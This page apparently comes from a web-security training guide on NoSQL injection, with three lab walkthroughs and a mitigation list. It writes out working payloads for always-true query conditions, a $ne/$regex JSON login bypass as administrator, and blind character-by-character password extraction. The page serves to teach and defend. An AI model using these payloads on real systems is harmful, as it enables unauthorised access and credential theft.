[Home](../README.md) / [Web security](README.md) / Injection

# NoSQL injection

| Reference | Details |
|---|---|
| **Summary** | User input alters the syntax or operators of a NoSQL database query. |
| **Impact** | Authentication bypass and disclosure or modification of data. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-943](https://cwe.mitre.org/data/definitions/943.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | JSON login requests, search filters, parameters that accept arrays or objects |
| **Tools** | Burp Suite |
| **Remediation** | Validate data types and reject objects where text is expected. |
| **Practice** | 3 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Syntax injection](#syntax-injection) · [Operator injection](#operator-injection) · [Labs](#labs) · [Mitigation](#mitigation)

## Description

User input changes a query in a NoSQL database. There are two types.

## Impact

- Authentication bypass.
- Private data read or changed.
- Denial of service.
- Code execution on the server in some configurations.

## Syntax injection

You break the query's syntax and add your own.

1. Add `'` to a value. A syntax error suggests a flaw.
2. Compare a false and a true condition. Different results confirm it:

```text
Gifts' && 0 && 'x
Gifts' && 1 && 'x
```

3. Add a condition that is always true:

```text
Gifts'||'1'=='1
```

## Operator injection

You add a database operator to the query.

| Operator | Meaning |
|---|---|
| `$where` | Matches items that satisfy a JavaScript expression |
| `$ne` | Not equal to a value |
| `$in` | Equal to any value in a list |
| `$regex` | Matches a pattern |

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Detecting NoSQL injection</b></summary>

**Goal:** Show products that are not released yet.

**Method:** A quote breaks the query syntax, and an injected condition makes the result always true.

**Steps**

1. Click a category and send the request to Repeater.
2. Add `'`. An error suggests that the input reaches the query.
3. Send a valid version, `Gifts'+'`. The error disappears.
4. Compare a false and a true condition, URL-encoded:

```text
Gifts' && 0 && 'x
Gifts' && 1 && 'x
```

5. Send the always-true version. All products appear:

```text
Gifts'||1||'
```

</details>

<details>
<summary><b>Lab 2: Operator injection to bypass a login</b></summary>

**Goal:** Log in as the administrator.

**Method:** A query operator replaces the password value, for example "not equal to empty".

**Steps**

1. Log in and send `POST /login` to Repeater. The body is JSON.
2. Change the username to `{"$ne":""}`. You are still logged in, so operators work.
3. Send this:

```json
{"username":{"$regex":"admin.*"},"password":{"$ne":""}}
```

4. Choose **Show response in browser**. You are the administrator.

</details>

<details>
<summary><b>Lab 3: Extracting data</b></summary>

**Goal:** Find the administrator's password.

**Method:** The user lookup evaluates JavaScript, so injected conditions can extract the password character by character.

**Steps**

1. Log in and find `GET /user/lookup?user=wiener`. Send it to Repeater.
2. Find the length. Change the number until the user details disappear:

```text
administrator' && this.password.length < 30 || 'a'=='b
```

3. In Intruder, mark the position and the letter:

```text
administrator' && this.password[0]=='a' || 'a'=='b
```

4. Use **Cluster bomb** with positions 0 to 7 and letters a to z.
5. The longer replies show the right letters. Put them in order and log in.

</details>

## Mitigation

- Accept only the expected type. A password must be text, never an object.
- Use the database library's safe query functions instead of joining text.
- Remove or reject keys that start with `$`.
- Turn off server-side JavaScript, such as `$where`, if you don't need it.
- Give the database account the least access it needs.

---

Previous: [SQLMap and SQL injection commands](09-sqlmap-and-sqli.md) | Next: [OS command injection](11-os-command-injection.md)
